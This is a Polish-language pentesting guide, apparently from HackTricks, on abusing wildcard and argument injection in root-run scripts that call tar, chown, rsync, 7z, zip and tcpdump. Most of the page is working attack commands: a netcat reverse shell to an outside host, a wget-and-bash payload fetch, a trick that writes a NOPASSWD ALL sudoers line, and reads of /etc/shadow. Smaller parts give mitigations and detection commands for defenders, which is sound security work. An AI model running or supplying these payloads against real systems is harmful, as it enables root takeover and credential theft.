# <span class="translation-source-anchor" id="wildcards-spare-tricks"></span>Sztuczki z symbolami wieloznacznymi

{{#include ../../banners/hacktricks-training.md}}

> *Glob* (czyli symbol wieloznaczny) **wstrzykiwanie argumentów** występuje, gdy uprzywilejowany skrypt uruchamia binarny plik uniksowy, taki jak `tar`, `chown`, `rsync`, `zip`, `7z`, …, z nieujętym w cudzysłów symbolem wieloznacznym, takim jak `*`.  
> Ponieważ powłoka rozwija symbol wieloznaczny **przed** uruchomieniem programu, napastnik, który może tworzyć pliki w katalogu roboczym, może spreparować nazwy plików zaczynające się od `-`, przez co zostaną zinterpretowane jako **opcje zamiast danych**, co umożliwia przemycenie dowolnych flag, a nawet poleceń.<sup>[[6]](#references)</sup>
> Ta strona zbiera przydatne techniki i najnowsze badania do 2026 roku.

Informacje o wyszukiwaniu uprzywilejowanych zadań znajdziesz w sekcji [cron i liczniki czasu systemd](../processes-crontab-systemd-dbus/cron-and-systemd-timers.md). Informacje o narażeniu rsync w kontekście konkretnego demona znajdziesz w sekcji [testy penetracyjne rsync](../../network-services-pentesting/873-pentesting-rsync.md).

## chown / chmod

Możesz **skopiować właściciela/grupę lub bity uprawnień z pliku referencyjnego** , nadużywając flagi `--reference`, gdy nazwa pliku wyglądająca jak opcja zostanie rozwinięta przez symbol wieloznaczny.<sup>[[6]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
# attacker-controlled directory
touch -- .drf.php
chmod 777 -- .drf.php
touch -- "--reference=.drf.php"   # ← filename becomes an argument
```

Gdy root uruchomi później coś takiego:

```bash
chown -R alice:alice *.php
chmod -R 644 *.php
```

Rozwinięte `--reference=.drf.php` ma pierwszeństwo przed jawnym właścicielem/trybem, przez co pasujące pliki dziedziczą metadane z pliku `.drf.php` (a przy powyższej konfiguracji stają się zapisywalne przez napastnika).<sup>[[6]](#references)</sup>

Przejrzyj cały uprzywilejowany program pomocniczy, a nie tylko jego wiersz `chown`. Zmiana właściciela może wyczyścić bity set-user-ID lub set-group-ID; [POSIX pozostawia przypadek uprzywilejowany do decyzji implementacji](https://pubs.opengroup.org/onlinepubs/9699919799.2013edition/functions/chown.html). Późniejsze `chmod` w tym samym zadaniu może przywrócić te bity plikom wybranym wcześniej, zmieniając wynik. Przed uznaniem tego za ścieżkę prowadzącą do uzyskania uprawnień do wykonywania kodu potwierdź rzeczywistą kolejność poleceń, zapisywalny katalog dopasowywany przez glob, zachowanie dotyczące plików i dowiązań, których dotyczy operacja, wynikowego właściciela i tryb oraz to, czy system plików respektuje set-user-ID. Jeśli nie można odczytać programu pomocniczego, te kroki pozostają nieznane.

*PoC i narzędzie*: [`wildpwn`](https://github.com/localh0t/wildpwn) (atak łączony).<sup>[[7]](#references)</sup>
Zobacz też klasyczny artykuł DefenseCode, aby poznać szczegóły.<sup>[[6]](#references)</sup>

---

## <span class="translation-source-anchor" id="gnu-cp-in-a-privileged-script"></span>GNU `cp` w uprzywilejowanym skrypcie

Sprawdź uruchamiany jako root skrypt, który kopiuje pliki z katalogu roboczego wybranego przez wywołującego, używając prostego globu, na przykład `cp .version * /etc/app/staged/`, jeśli użytkownik o niższych uprawnieniach może tam tworzyć nazwy plików. GNU `cp` może zinterpretować rozwiniętą z `*` nazwę pliku zaczynającą się od łącznika jako opcję. Opcja `--preserve=mode` może zachować bity trybu pliku źródłowego w nowej kopii, a `--target-directory` może zmienić miejsce docelowe kopiowania. Aby potwierdzić którykolwiek z tych skutków, należy zweryfikować dokładną gałąź skryptu, stan katalogu docelowego, efektywne uprawnienia, politykę systemu plików i zachowanie GNU `cp`; sama treść reguły sudo lub skryptu nie dowodzi eskalacji. Dodanie prefiksu `./` do argumentów lub zakończenie analizy opcji przez `--` zapobiega takiej interpretacji nazw zaczynających się od łącznika w GNU `cp` ([FAQ GNU Coreutils](https://www.gnu.org/software/coreutils/faq/coreutils-faq.html), [`cp`](https://www.gnu.org/software/coreutils/manual/html_node/cp-invocation.html)).

---

## tar

### GNU tar

Wykonuj dowolne polecenia, nadużywając funkcji **checkpoint** GNU tar i akcji punktów kontrolnych.<sup>[[10]](#references)</sup>

```bash
# attacker-controlled directory
echo 'echo pwned > /tmp/pwn' > shell.sh
chmod +x shell.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
```

Gdy root uruchomi np. `tar -czf /root/backup.tgz *`, `shell.sh` zostanie wykonany z uprawnieniami roota.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="bsdtar--macos-compressor-override-caveat"></span>Zastrzeżenie dotyczące nadpisywania kompresora w bsdtar / macOS

Domyślny `tar` w nowszych wersjach macOS (oparty na `libarchive`) *nie* udostępnia interfejsu GNU tar `--checkpoint`, ale bsdtar dokumentuje opcję **--use-compress-program** , która pozwala wybrać zewnętrzny kompresor.<sup>[[11]](#references)</sup>

```bash
# macOS example
touch -- "--use-compress-program=sh"
```
Gdy uprzywilejowany skrypt uruchamia `tar -cf backup.tar *`, przez `PATH` ofiary wybierany jest program `sh`, który bsdtar uruchamia jako kompresor.<sup>[[11]](#references)</sup> Dowodzi to wstrzyknięcia opcji, ale samo w sobie nie stanowi niezawodnego sposobu wykonywania dowolnych poleceń: nazwa pliku utworzona przez rozwinięcie symbolu wieloznacznego nie może zawierać `/`, a bsdtar przekazuje dane archiwum, a nie wybrane przez atakującego polecenie powłoki. Do wykonania kodu potrzebny jest dodatkowo kontrolowany plik wykonywalny wyszukiwany przez `PATH` albo inny kanał argumentów pozwalający wskazać przydatny program.

---

## rsync

`rsync` umożliwia nadpisanie zdalnej powłoki lub zdalnego pliku binarnego za pomocą flag wiersza poleceń, takich jak `-e` i `--rsync-path`.<sup>[[12]](#references)</sup>

```bash
# attacker-controlled directory
touch -- "-e sh shell.sh"        # -e <cmd> => use <cmd> instead of ssh
```

Jeśli root później zarchiwizuje katalog poleceniem `rsync -az * backup:/srv/`, wstrzyknięta flaga może uruchomić powłokę za pośrednictwem mechanizmu zdalnej powłoki.<sup>[[7]](#references)[[12]](#references)</sup>

*Przykład działania*: [`wildpwn`](https://github.com/localh0t/wildpwn) (tryb `rsync`).

---

## 7-Zip / 7z / 7za

Nawet jeśli uprzywilejowany skrypt *zabezpieczająco* poprzedza symbol wieloznaczny ciągiem `--` (aby wyłączyć interpretowanie opcji), interfejs CLI 7-Zip akceptuje **pliki listy plików** , których nazwy poprzedzono znakiem `@`. W połączeniu z dowiązaniem symbolicznym pozwala to *wykraść dowolne pliki*.<sup>[[13]](#references)</sup>

```bash
# directory writable by low-priv user
cd /path/controlled
ln -s /etc/shadow   root.txt      # file we want to read
touch @root.txt                  # tells 7z to use root.txt as file list
```

Jeśli root wykona na przykład:

```bash
7za a /backup/`date +%F`.7z -t7z -snl -- *
```

7-Zip spróbuje odczytać `root.txt` (→ `/etc/shadow`) jako listę plików, po czym przerwie działanie, **wypisując jej zawartość na stderr**.<sup>[[13]](#references)</sup>

Działa to mimo `-- *`, ponieważ interfejs CLI 7-Zip jawnie akceptuje zarówno zwykłe nazwy plików, jak i `@listfiles` jako argumenty pozycyjne, więc nazwa dosłowna, taka jak `@root.txt`, nadal jest traktowana w specjalny sposób.<sup>[[13]](#references)</sup>

---

## zip

### <span class="translation-source-anchor" id="archive-name-injection-in-info-zip-zip--t"></span>Wstrzyknięcie nazwy archiwum w Info-ZIP `zip -T`

Osobny punkt podatny występuje, gdy uprzywilejowany wrapper **testuje archiwum o nazwie wskazanej przez atakującego** za pomocą `zip -T`, nawet jeśli przekazuje tę nazwę jako jeden argument ujęty w cudzysłów i nigdy nie rozwija `*`. Dotknięte problemem kompilacje Info-ZIP dla systemów Unix wstawiają ścieżkę archiwum do polecenia używanego do uruchomienia programu testującego. Metaznaki powłoki w **nazwie pliku** archiwum — nie we wpisie archiwum ani we wstrzykniętej opcji `-TT` — mogą wówczas doprowadzić do wykonania poleceń z uprawnieniami wrappera.<sup>[[19]](#references)[[20]](#references)</sup>

Sprawdź status poprawek zainstalowanego pakietu: Debian naprawił ten problem w `zip` 3.0-16, a poprawki przeniesione przez dostawców mogą występować w innych wersjach. Kompilacja `zip` dla macOS nie była podatna na problem opisany w pierwotnym zgłoszeniu.<sup>[[19]](#references)[[21]](#references)</sup>

W tymczasowym katalogu testowym, na kompilacji podatnej na problem, ten nieszkodliwy test tworzy archiwum, którego dosłowna nazwa zawiera składnię powłoki, a następnie zleca `zip -T` jego sprawdzenie. Plik ze znacznikiem pokazuje, że polecenie programu testującego zostało zinterpretowane przez powłokę; **nie** wymaga to kontroli nad zawartością archiwum poza utworzeniem prawidłowego archiwum.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
printf 'test\n' > input.txt
zip "';id >marker;'.zip" input.txt
zip -T "';id >marker;'.zip"
cat marker
```

### <span class="translation-source-anchor" id="option-looking-member-filenames"></span>Nazwy plików wyglądające jak opcje

Istnieją dwie inne praktyczne podstawowe techniki, gdy aplikacja przekazuje kontrolowane przez użytkownika nazwy plików do `zip` (bezpośrednio przez symbol wieloznaczny lub przez wyliczanie nazw bez `--`). Wymagają one kontroli nad argumentami przekazywanymi jako *members* , a nie nad ścieżką archiwum.<sup>[[2]](#references)[[3]](#references)</sup>

- RCE przez test hook: `-T` włącza „testowanie archiwum”, a `-TT <cmd>` zastępuje program testujący dowolnym programem (długa forma: `--unzip-command <cmd>`). Jeśli możesz wstrzykiwać nazwy plików zaczynające się od `-`, rozdziel flagi między osobne nazwy plików, aby zadziałało parsowanie krótkich opcji.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
# Attacker-controlled filenames (e.g., in an upload directory)
# 1) A file literally named: -T
# 2) A file named: -TT wget 10.10.14.17 -O s.sh; bash s.sh; echo x
# 3) Any benign file to include (e.g., data.pcap)
# When the privileged code runs: zip out.zip <files...>
# zip will execute: wget 10.10.14.17 -O s.sh; bash s.sh; echo x
```

Uwagi
- NIE próbuj używać jednej nazwy pliku, takiej jak `'-T -TT <cmd>'` — krótkie opcje są analizowane znak po znaku i to nie zadziała. Użyj osobnych tokenów, jak pokazano.<sup>[[3]](#references)</sup>
- Jeśli aplikacja usuwa ukośniki z nazw plików, pobierz plik z samego hosta/IP (domyślna ścieżka `/index.html`), zapisz go lokalnie za pomocą `-O`, a następnie uruchom.<sup>[[3]](#references)</sup>
- Możesz debugować parsowanie za pomocą `-sc` (wyświetla przetworzone argv) lub `-h2` (więcej pomocy), aby zrozumieć, jak przetwarzane są twoje tokeny.<sup>[[3]](#references)</sup>

Przykład (lokalne działanie w zip 3.0).<sup>[[3]](#references)</sup>

```bash
zip test.zip -T '-TT wget 10.10.14.17/shell.sh' test.pcap    # fails to parse
zip test.zip -T '-TT wget 10.10.14.17 -O s.sh; bash s.sh' test.pcap  # runs wget + bash
```

- Eksfiltracja/wyciek danych: jeśli warstwa webowa wyświetla stdout/stderr programu `zip` (częste w naiwnych wrapperach), wstrzyknięte flagi, takie jak `--help`, lub błędy spowodowane nieprawidłowymi opcjami pojawią się w odpowiedzi HTTP, potwierdzając wstrzyknięcie do wiersza poleceń i ułatwiając dostrajanie ładunku.<sup>[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="additional-option-injection-candidates"></span>Dodatkowe możliwości wstrzykiwania opcji

Gdy uprzywilejowany wrapper rozwija symbol wieloznaczny w zapisywalnym katalogu, warto sprawdzić te udokumentowane mechanizmy obsługi opcji.<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

| Binarne | Flaga do nadużycia | Działanie |
| --- | --- | --- |
| `flock` | `-c <cmd>` | Przekazanie ciągu polecenia do powłoki |
| `git`   | `-c core.sshCommand=<cmd>` | Użyj `<cmd>` zamiast SSH do pobierania/wysyłania danych Git |
| `scp`   | `-S <program>` | Użyj alternatywnego programu połączeniowego zgodnego z SSH |

Te podstawowe techniki warto sprawdzać także poza klasycznymi przypadkami *tar/rsync/zip* .

---

## <span class="translation-source-anchor" id="hunting-vulnerable-wrappers-and-jobs"></span>Wyszukiwanie podatnych wrapperów i zadań

Najnowsze analizy przypadków i wskazówki dotyczące wykrywania pokazują, że wstrzykiwanie przez symbole wieloznaczne/argv nie jest już problemem ograniczonym do **cron + tar** .<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup> Ta sama klasa błędów wciąż pojawia się w:

- funkcjach internetowych, które „pobierają wszystko jako zip/tar” z katalogów przesyłania kontrolowanych przez atakującego
- powłokach debugowania dostawców/urządzeń, które udostępniają wrapper **tcpdump** z kontrolowanymi przez atakującego polami nazwy pliku/filtra
- zadaniach tworzenia kopii zapasowych lub rotacji, które uruchamiają `tar`, `rsync`, `7z`, `zip`, `chown` lub `chmod` w zapisywalnych katalogach

Przydatne polecenia do wstępnej analizy (wywołanie `pspy` korzysta z udokumentowanych flag zdarzeń procesów/plików i interwału).<sup>[[14]](#references)</sup>

```bash
# Hunt for interesting binaries fed with globs or positional user data
rg -n --hidden --follow \
  '(tar|bsdtar|rsync|zip|7z|7za|chown|chmod|tcpdump).*(\*|\$@|\$\*)' \
  /etc /opt /usr/local /srv 2>/dev/null

# Watch real argv during cron/systemd execution
pspy64 -pf -i 1000 | rg 'tar|rsync|zip|7z|tcpdump|chown|chmod'

# Sudoers rules that constrain one argument but still allow extra flags
sudo -l
rg -n 'tcpdump|zip|tar|rsync' /etc/sudoers /etc/sudoers.d 2>/dev/null
```

Szybkie wskazówki:

- `-- *` to dobre rozwiązanie w przypadku wielu narzędzi GNU, ale **nie** w przypadku `7z`/`7za`, ponieważ `@listfiles` są analizowane osobno.<sup>[[13]](#references)</sup>
- W przypadku `zip` szukaj opakowań, które bezpośrednio wyliczają nazwy plików kontrolowane przez użytkownika; rozdzielanie krótkich opcji (`-T` + `-TT <cmd>`) nadal działa nawet bez globu powłoki.<sup>[[2]](#references)[[3]](#references)</sup>
- W przypadku `tcpdump` zwróć szczególną uwagę na opakowania, które pozwalają kontrolować argumenty określające **nazwy plików wyjściowych**, **ustawienia rotacji** lub **odtwarzanie plików przechwytywania** .<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="tcpdump-rotation-hooks--g-w-z-rce-via-argv-injection-in-wrappers"></span>Mechanizmy rotacji tcpdump (-G/-W/-z): RCE przez wstrzyknięcie do argv w opakowaniach

Gdy ograniczona powłoka lub opakowanie dostawcy tworzy wiersz poleceń `tcpdump` przez łączenie pól kontrolowanych przez użytkownika (np. parametru „nazwa pliku”) bez ścisłego cytowania lub walidacji, można przemycić dodatkowe flagi `tcpdump`. Połączenie `-G` (rotacja zależna od czasu), `-W` (ograniczenie liczby plików) i `-z <cmd>` (polecenie wykonywane po rotacji) umożliwia wykonanie dowolnego polecenia jako użytkownik uruchamiający tcpdump (często root na urządzeniach).<sup>[[1]](#references)[[4]](#references)[[18]](#references)</sup>

Preconditions:

- Możesz wpływać na `argv` przekazywane do `tcpdump` (np. za pomocą opakowania takiego jak `/debug/tcpdump --filter=... --file-name=<HERE>`).<sup>[[4]](#references)[[18]](#references)</sup>
- Opakowanie nie oczyszcza nazwy pliku ze spacji ani tokenów zaczynających się od `-`.<sup>[[4]](#references)</sup>

Klasyczny PoC (uruchamia skrypt odwrotnej powłoki z zapisywalnej ścieżki).<sup>[[4]](#references)[[18]](#references)</sup>

```sh
# Reverse shell payload saved on the device (e.g., USB, tmpfs)
cat > /mnt/disk1_1/rce.sh <<'EOF'
#!/bin/sh
rm -f /tmp/f; mknod /tmp/f p; cat /tmp/f|/bin/sh -i 2>&1|nc 192.0.2.10 4444 >/tmp/f
EOF
chmod +x /mnt/disk1_1/rce.sh

# Inject additional tcpdump flags via the unsafe "file name" field
/debug/tcpdump --filter="udp port 1234" \
  --file-name="test -i any -W 1 -G 1 -z /mnt/disk1_1/rce.sh"

# On the attacker host
nc -6 -lvnp 4444 &
# Then send any packet that matches the BPF to force a rotation
printf x | nc -u -6 [victim_ipv6] 1234
```

Details:

- `-G 1` rotuje plik co sekundę, a `-W 1` zatrzymuje działanie po utworzeniu jednego pliku po rotacji; przed rotacją przechwytywanie musi odebrać pasujący pakiet.<sup>[[18]](#references)</sup>
- `-z <cmd>` uruchamia polecenie wykonywane po rotacji raz na każdą rotację i przekazuje jako argument ścieżkę zamkniętego pliku zapisu; upewnij się, że obsługa argumentów przez skrypt lub interpreter jest zgodna z twoim ładunkiem.<sup>[[18]](#references)</sup>

Warianty niewymagające nośników wymiennych:

- Jeśli masz inny sposób zapisu plików (np. osobne opakowanie polecenia umożliwiające przekierowanie wyjścia), umieść skrypt w znanej lokalizacji i wywołaj `-z /path/script.sh`; w razie potrzeby skrypt powinien sam uruchomić `/bin/sh`.<sup>[[18]](#references)</sup>
- Jeśli opakowanie dostawcy pozwala wybrać ścieżkę pliku po rotacji, sprawdź tę kontrolę ścieżki wyłącznie w połączeniu z poleceniem wykonywanym po rotacji, które interpretuje argument wskazujący plik zapisu; sama kontrola ścieżki nie powoduje wykonania zawartości pliku.<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="sudoers-tcpdump-with-wildcardsadditional-args--arbitrary-writeread-and-root"></span>sudoers: tcpdump z symbolami wieloznacznymi/dodatkowymi argumentami → dowolny zapis/odczyt i uprawnienia roota

Przykład antywzorca w sudoers:<sup>[[3]](#references)</sup>

```text
(ALL : ALL) NOPASSWD: /usr/bin/tcpdump -c10 -w/var/cache/captures/*/<GUID-PATTERN> -F/var/cache/captures/filter.<GUID-PATTERN>
```

Reguła pozostawia dostępnych kilka opcji obsługiwanych przez udokumentowany parser tcpdump:<sup>[[3]](#references)[[18]](#references)</sup>
- Glob `*` i liberalne wzorce ograniczają tylko pierwszy argument `-w`. `tcpdump` akceptuje wiele opcji `-w`; obowiązuje ostatnia.<sup>[[3]](#references)[[18]](#references)</sup>
- Reguła nie blokuje innych opcji, więc dozwolone są m.in. `-Z`, `-r` i `-V`.<sup>[[3]](#references)[[18]](#references)</sup>

Odpowiednie mechanizmy opisano poniżej.<sup>[[3]](#references)[[18]](#references)</sup>
- Zmień ścieżkę docelową za pomocą drugiego `-w` (pierwszy spełnia tylko wymóg sudoers).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ \
  -w /dev/shm/out.pcap \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Użyj przechodzenia po ścieżce w pierwszym `-w`, aby wyjść poza ograniczone drzewo katalogów.<sup>[[3]](#references)</sup>

```bash
sudo tcpdump -c10 \
  -w/var/cache/captures/a/../../../../dev/shm/out \
  -F/var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Wymuś właściciela pliku wyjściowego za pomocą `-Z root` (tworzy pliki należące do roota w dowolnej lokalizacji).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -w /dev/shm/root-owned \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Zapis w formacie PCAP przez odtworzenie spreparowanego przechwycenia za pomocą `-r`. Wyjście `-w` zawiera binarne nagłówki PCAP, więc **nie** umożliwia dowolnego zapisu dokładnych bajtów. Odbiornik tekstowy, taki jak sudoers, może mimo to zaakceptować późniejszy wiersz ładunku, nawet jeśli odrzuci nagłówek jako niepoprawną składnię; przed poleganiem na tym zapisie sprawdź działanie tego odbiornika.<sup>[[3]](#references)[[18]](#references)</sup>

<details>
<summary>Odtwórz plik PCAP zawierający osadzony wiersz sudoers</summary>

```bash
# On attacker box: craft a UDP packet stream that carries the target line
printf '\n\nfritz ALL=(ALL:ALL) NOPASSWD: ALL\n' > sudoers
sudo tcpdump -w sudoers.pcap -c10 -i lo -A udp port 9001 &
cat sudoers | nc -u 127.0.0.1 9001; kill %1

# On victim (sudoers rule allows tcpdump as above)
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -r sudoers.pcap -w /etc/sudoers.d/1111-aaaa \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
# The output begins with PCAP bytes; validate the target parser before using it.
```

</details>

- Dowolny odczyt plików/wyciek sekretów za pomocą `-V <file>` (interpretuje listę plików do zapisania). Diagnostyka błędów często powtarza wiersze, ujawniając ich zawartość.<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -V /root/root.txt \
  -w /tmp/dummy \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

---



## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [GTFOBins — tcpdump](https://gtfobins.github.io/gtfobins/tcpdump/)
- [2] [GTFOBins — zip](https://gtfobins.github.io/gtfobins/zip/)
- [3] [0xdf — zrzut HTB: wstrzyknięcie argumentu zip prowadzące do RCE + eskalacja uprawnień przez błędną konfigurację sudo dla tcpdump](https://0xdf.gitlab.io/2025/11/04/htb-dump.html)
- [4] [FiberGateway GR241AG — pełny łańcuch exploita](https://r0ny.net/FiberGateway-GR241AG-Full-Exploit-Chain/)
- [5] [Elastic — wykryto potencjalne uruchomienie powłoki przez wstrzyknięcie symbolu wieloznacznego](https://www.elastic.co/guide/en/security/current/prebuilt-rule-8-19-20-potential-shell-via-wildcard-injection-detected.html)
- [6] [Powrót do przyszłości: szalone użycie symboli wieloznacznych w systemie Unix (DefenseCode)](https://www.exploit-db.com/papers/33930)
- [7] [wildpwn](https://github.com/localh0t/wildpwn)
- [8] [Wywołanie `chown` z GNU Coreutils](https://www.gnu.org/software/coreutils/manual/html_node/chown-invocation.html)
- [9] [Wywołanie `chmod` z GNU Coreutils](https://www.gnu.org/software/coreutils/manual/html_node/chmod-invocation.html)
- [10] [Punkty kontrolne GNU tar](https://www.gnu.org/software/tar/manual/html_section/checkpoints.html)
- [11] [Podręcznik bsdtar(1)](https://man.freebsd.org/cgi/man.cgi?query=bsdtar&sektion=1)
- [12] [Podręcznik rsync(1)](https://download.samba.org/pub/rsync/rsync.1)
- [13] [Składnia wiersza poleceń 7-Zip](https://7-zip.opensource.jp/chm/cmdline/syntax.htm)
- [14] [pspy](https://github.com/DominicBreuker/pspy)
- [15] [Podręcznik flock(1)](https://kernel.googlesource.com/pub/scm/utils/util-linux/util-linux/+/refs/tags/v2.41.1/sys-utils/flock.1.adoc)
- [16] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [17] [Podręcznik OpenBSD `scp`](https://man.openbsd.org/scp)
- [18] [Podręcznik tcpdump(8)](https://man7.org/linux/man-pages/man8/tcpdump.8.html)
- [19] [Harry Sintonen — wstrzyknięcie poleceń przez opcję test w Info-ZIP](https://sintonen.fi/advisories/infozip-test-option-command-injection.txt)
- [20] [oss-security — ujawnienie wstrzyknięcia poleceń przez opcję test w Info-ZIP](https://www.openwall.com/lists/oss-security/2026/08/14/1)
- [21] [Debian — poprawka dotycząca wstrzykiwania poleceń w Info-ZIP](https://sources.debian.org/data/main/z/zip/3.0-16/debian/patches/fix-command-injection.patch)
{{#include ../../banners/hacktricks-training.md}}
